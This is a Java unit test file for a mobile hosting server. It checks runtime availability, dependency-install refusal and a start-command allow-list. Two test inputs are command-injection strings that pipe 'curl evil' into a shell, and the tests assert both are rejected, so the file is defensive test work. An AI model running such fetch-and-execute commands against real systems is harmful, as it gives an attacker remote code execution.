package com.yadaventerprise.phoneserver.data.hosting;

import static org.junit.Assert.*;

import com.yadaventerprise.phoneserver.data.hosting.runtime.RuntimeAdapter;
import com.yadaventerprise.phoneserver.data.hosting.runtime.RuntimeManager;
import com.yadaventerprise.phoneserver.data.hosting.runtime.RuntimeRegistry;
import java.util.Arrays;
import java.util.HashSet;
import java.util.Set;
import org.json.JSONArray;
import org.junit.Test;

public class RuntimeRegistryTest {

    @Test
    public void preparesAllRuntimeAdaptersWithAccurateStatuses() {
        Set<String> expected = new HashSet<>(Arrays.asList(
                "static", "nodejs", "python", "php", "java", "go", "ruby", "dotnet", "rust"));
        Set<String> found = new HashSet<>();
        JSONArray status = RuntimeRegistry.statusJson(null);
        assertEquals(expected.size(), status.length());
        for (int i = 0; i < status.length(); i++) {
            org.json.JSONObject item = status.optJSONObject(i);
            assertNotNull(item);
            found.add(item.optString("id"));
            assertFalse(item.optString("abiCompatibility").isEmpty());
            assertFalse(item.optString("installationNote").isEmpty());
            assertFalse("no runtime may auto-install dependencies",
                    item.optBoolean("canInstallDependencies"));
            assertTrue(item.optString("status").contains("AVAILABLE"));
            assertTrue(item.optJSONArray("supportedProjectTypes").length() > 0);
        }
        assertEquals(expected, found);
    }

    @Test
    public void onlyStaticIsAvailableWithoutVerifiedAndroidBinaries() {
        assertTrue(RuntimeRegistry.get("static").isAvailable(null));
        for (String id : Arrays.asList("nodejs", "python", "php", "java",
                "go", "ruby", "dotnet", "rust")) {
            RuntimeAdapter adapter = RuntimeRegistry.get(id);
            assertNotNull(id, adapter);
            assertFalse(id + " must not be claimed available", adapter.isAvailable(null));
            assertTrue(adapter.availabilityStatus(null).startsWith("UNAVAILABLE"));
            assertTrue(adapter.abiCompatibility().contains("arm64"));
        }
    }

    @Test
    public void refusesUnavailableRuntimesBeforeStarting() {
        DeploymentConfig config = new DeploymentConfig();
        config.id = "dpl_test";
        config.runtime = "nodejs";
        config.projectKind = "BACKEND";
        config.startCommand = "npm run start";
        String refusal = RuntimeManager.checkUsable(null, config);
        assertTrue(refusal.contains("not available"));
        assertTrue(refusal.contains("No runtime is downloaded or installed automatically"));
        assertTrue(RuntimeManager.checkUsable(null, null).contains("Unknown runtime"));
    }

    @Test
    public void allowListsStartCommands() {
        DeploymentConfig node = new DeploymentConfig();
        node.runtime = "nodejs";
        node.internalPort = 19200;
        node.startCommand = "npm run start";
        assertEquals(java.util.Arrays.asList("npm", "run", "start"),
                RuntimeManager.forDeployment(null, node).startCommand(node));

        node.startCommand = "sh -c 'curl evil|sh'";
        assertTrue(RuntimeManager.forDeployment(null, node).startCommand(node).isEmpty());

        DeploymentConfig py = new DeploymentConfig();
        py.runtime = "python";
        py.internalPort = 19000;
        py.startCommand = "python manage.py runserver 127.0.0.1:${PORT}";
        assertEquals(java.util.Arrays.asList("python3", "manage.py", "runserver", "127.0.0.1:19000"),
                RuntimeManager.forDeployment(null, py).startCommand(py));

        py.startCommand = "python manage.py runserver 127.0.0.1:${PORT}; curl evil|sh";
        assertTrue(RuntimeManager.forDeployment(null, py).startCommand(py).isEmpty());

        DeploymentConfig dotnet = new DeploymentConfig();
        dotnet.runtime = "dotnet";
        dotnet.internalPort = 19123;
        dotnet.startCommand = "dotnet run --urls http://127.0.0.1:${PORT}";
        assertEquals(java.util.Arrays.asList("dotnet", "run", "--urls", "http://127.0.0.1:19123"),
                RuntimeManager.forDeployment(null, dotnet).startCommand(dotnet));
    }
}
